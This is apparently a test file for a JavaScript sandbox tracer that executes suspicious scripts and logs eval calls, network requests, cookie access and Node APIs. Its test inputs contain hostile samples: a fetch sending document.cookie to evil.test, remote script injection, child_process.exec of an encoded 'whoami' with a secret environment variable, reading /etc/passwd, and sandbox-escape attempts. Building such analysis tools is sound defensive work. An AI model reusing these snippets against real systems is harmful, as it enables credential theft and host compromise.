import test from 'node:test';
import assert from 'node:assert/strict';
import { traceCode, traceReport, instrument } from '../src/trace.js';

const apis = r => r.events.map(e => e.api);
const consoleOf = r => r.events.filter(e => e.type === 'console').map(e => e.args.join(' '));

test('прямой eval видит локальные переменные и объявляет var', () => {
  const r = traceCode('(function(){var x=5;eval("var y=x+1");console.log(y)})();eval("var g=7");console.log(g)');
  assert.deepEqual(consoleOf(r), ['6', '7']);
  assert.equal(r.codes.length, 2);
});
test('вложенный eval, косвенный eval, Function, строковый таймер', () => {
  const r = traceCode(`eval("eval('console.log(1)')");(0,eval)("console.log(2)");window["ev"+"al"]("console.log(3)");
    (function(){}).constructor("console.log(4)")();setTimeout("console.log(5)",1000)`);
  assert.deepEqual(consoleOf(r), ['1', '2', '3', '4', '5']);
  for (const s of ['console.log(1)', 'console.log(2)', 'console.log(3)', 'console.log(4)', 'console.log(5)']) assert.ok(r.codes.some(c => c.code === s), s);
});
test('сеть, cookie, DOM', () => {
  const r = traceCode(`fetch("https://evil.test/a",{method:"POST",body:document.cookie}).then(x=>x.json()).then(()=>{var i=new Image();i.src="https://pix.test/p"});
    var x=new XMLHttpRequest();x.open("GET","https://xhr.test/");x.onload=()=>localStorage.setItem("k","v");x.send();
    var s=document.createElement("script");s.src="https://cdn.test/s.js";document.head.appendChild(s);location.href="https://go.test/"`);
  assert.deepEqual([...r.urls].sort(), ['https://cdn.test/s.js', 'https://evil.test/a', 'https://go.test/', 'https://pix.test/p', 'https://xhr.test/']);
  assert.ok(apis(r).includes('localStorage.setItem'));
  assert.match(traceReport(r), /evil\.test/);
});
test('среда Node: require, Buffer, process.env', () => {
  const r = traceCode(`const cp=require("child_process");cp.exec(Buffer.from("d2hvYW1p","base64").toString()+" "+process.env.SECRET,(e,o)=>console.log("cb"));`);
  assert.equal(r.env, 'node');
  assert.ok(r.strings.includes('whoami'));
  assert.deepEqual(r.events.find(e => e.api === 'child_process.exec').args[0], 'whoami undefined');
  assert.ok(consoleOf(r).includes('cb'));
});
test('ES-модуль', () => {
  const r = traceCode('import fs from "node:fs";export const a=1;fs.readFileSync("/etc/passwd")');
  assert.ok(apis(r).includes('fs.readFileSync'), JSON.stringify(r.notes));
});
test('заглушки похожи на родные', () => {
  const r = traceCode('console.log(fetch.toString(),Function.toString(),typeof window.nope,navigator.webdriver,eval.toString())');
  assert.equal(consoleOf(r)[0], 'function fetch() { [native code] } function Function() { [native code] } undefined false function eval() { [native code] }');
});
test('хост недоступен', () => {
  const r = traceCode(`var o=[];for(const f of [()=>this.constructor.constructor("return process")(),()=>fetch.constructor("return process")(),()=>console.log.constructor("return require")(),()=>document.constructor.constructor("return process")()]){try{o.push(typeof f())}catch(e){o.push(e.name)}}console.log(o.join())`, { env: 'browser' });
  assert.equal(consoleOf(r)[0], 'ReferenceError,ReferenceError,ReferenceError,ReferenceError');
});
test('бесконечный цикл и поток событий ограничены', () => {
  const t0 = Date.now();
  const a = traceCode('console.log("до");while(true){}', { timeoutMs: 1500 });
  assert.deepEqual(consoleOf(a), ['до']);
  assert.ok(a.notes.length);
  const b = traceCode('let i=0;setInterval(()=>{for(;;)console.log(i++)},1)', { timeoutMs: 1500 });
  assert.ok(b.events.length <= 5000 && b.notes.some(n => /переполнен/.test(n)));
  assert.ok(Date.now() - t0 < 8000);
});
test('разметка не ломает вложенные вызовы', () => assert.equal(instrument('eval(eval("1"))'), '(__tb_a(),eval(__tb_h((__tb_a(),eval(__tb_h("1"))))))'));
test('отчёт не пропускает управляющие последовательности терминала', () => {
  const r = traceCode('fetch("https://a.test/\\x1b[2J");navigator.clipboard["\\x1b]0;x\\x07"]();throw new Error("\\x1b[31m")');
  assert.doesNotMatch(traceReport(r), /[\x1b\x07]/);
});
test('повторы ловушек не вытесняют важное', () => {
  const r = traceCode('for(var i=0;i<20000;i++)(function(){}).constructor("debugger")();fetch("https://late.test/")');
  assert.deepEqual(r.urls, ['https://late.test/']);
  assert.equal(r.events.find(e => e.type === 'code').count, 20000);
});
